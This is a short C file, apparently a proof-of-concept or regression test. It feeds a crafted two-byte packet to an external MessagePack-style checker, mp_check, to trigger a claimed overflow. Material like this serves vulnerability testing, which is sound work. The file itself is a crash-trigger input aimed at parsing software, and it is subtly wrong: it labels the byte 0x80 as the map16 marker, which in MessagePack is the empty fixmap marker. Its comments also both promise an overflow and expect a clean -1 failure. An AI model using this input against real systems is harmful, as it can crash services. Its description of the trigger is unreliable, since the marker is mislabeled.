#include <stdint.h>
#include <stddef.h>
#include <stdio.h>

#define MP_MAP16 0x80

int mp_check(const uint8_t *data, size_t size);

int main() {
    // Crafting a packet that will trigger the vulnerability
    uint8_t packet[2] = {MP_MAP16, 0xFF}; // This will cause an overflow
    int result = mp_check(packet, sizeof(packet));
    printf("Check result: %d\n", result); // Expecting -1 for failure
    return 0;
}
